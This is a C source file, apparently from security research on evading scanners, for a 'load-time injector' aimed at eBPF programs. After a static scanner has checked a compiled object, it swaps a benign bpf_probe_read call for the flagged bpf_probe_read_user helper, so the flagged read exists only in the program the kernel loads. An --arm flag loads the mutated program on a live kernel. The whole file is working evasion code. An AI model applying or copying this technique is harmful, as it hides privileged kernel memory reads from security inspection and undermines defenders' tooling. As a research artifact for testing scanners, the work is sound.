/*
 * patch_loader.c — the R4 load-time injector.
 *
 * Opens the compiled object AFTER a static scanner has read it, finds the benign
 * #4 bpf_probe_read call, and rewrites its immediate to #112 bpf_probe_read_user.
 * The flagged user-memory read therefore exists only in the program that reaches
 * BPF_PROG_LOAD — never in the .o the scanner inspected (evasion-taxonomy R4).
 *
 * Default (--show, implicit): read the parsed instructions, print the call site
 * BEFORE and AFTER the rewrite, and load NOTHING. This proves the differential
 * with no kernel and no offensive effect.
 *
 * Gated (--arm): actually install the mutated instructions and load on the live
 * kernel. This is the gated operator step; it must run --privileged in the
 * disposable guest and performs no exfiltration (the read result is dropped in a
 * map). Not taken by default.
 *
 * Build: gcc -O2 -Wall patch_loader.c -o patch_loader -lbpf
 */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <bpf/libbpf.h>

#define FN_PROBE_READ       4     /* bpf_probe_read       — benign, unflagged on disk */
#define FN_PROBE_READ_USER  112   /* bpf_probe_read_user  — FLAGGED helper id */
#define BPF_CALL_CODE       0x85  /* BPF_JMP | BPF_CALL */

int main(int argc, char **argv)
{
	int arm = 0;
	const char *path = NULL;
	for (int i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--arm")) arm = 1;
		else if (!strcmp(argv[i], "--show")) arm = 0;
		else path = argv[i];
	}
	if (!path) {
		fprintf(stderr, "usage: %s [--show|--arm] <object.bpf.o>\n", argv[0]);
		return 2;
	}

	struct bpf_object *obj = bpf_object__open_file(path, NULL);
	if (!obj) { fprintf(stderr, "open failed: %s\n", path); return 1; }

	struct bpf_program *prog;
	int patched = 0;
	bpf_object__for_each_program(prog, obj) {
		const struct bpf_insn *ins = bpf_program__insns(prog);
		size_t n = bpf_program__insn_cnt(prog);
		struct bpf_insn *copy = calloc(n ? n : 1, sizeof(*copy));
		if (!copy) { fprintf(stderr, "oom\n"); bpf_object__close(obj); return 1; }
		memcpy(copy, ins, n * sizeof(*copy));

		for (size_t i = 0; i < n; i++) {
			if (copy[i].code == BPF_CALL_CODE && copy[i].src_reg == 0 &&
			    copy[i].imm == FN_PROBE_READ) {
				printf("  [%s] insn %zu BEFORE: call imm=%d   "
				       "(bpf_probe_read  — benign, unflagged; this is what the scanner saw)\n",
				       bpf_program__name(prog), i, copy[i].imm);
				copy[i].imm = FN_PROBE_READ_USER;
				printf("  [%s] insn %zu AFTER : call imm=%d "
				       "(bpf_probe_read_user — FLAGGED #112, never present in the scanned .o)\n",
				       bpf_program__name(prog), i, copy[i].imm);
				patched++;
			}
		}

		if (arm && patched) {
			if (bpf_program__set_insns(prog, copy, n))
				fprintf(stderr, "  set_insns failed for %s\n", bpf_program__name(prog));
		}
		free(copy);
	}

	if (!patched) {
		fprintf(stderr, "no #4 patch site found — wrong object?\n");
		bpf_object__close(obj);
		return 1;
	}

	if (arm) {
		if (bpf_object__load(obj)) {
			fprintf(stderr, "  load/verify failed (expected off the gated privileged guest)\n");
			bpf_object__close(obj);
			return 1;
		}
		printf("  ARMED: mutated program loaded — call #112 is now in-kernel.\n");
	} else {
		printf("  (show-only: nothing loaded. Re-run with --arm on the gated VM to load the mutated program.)\n");
	}

	bpf_object__close(obj);
	return 0;
}
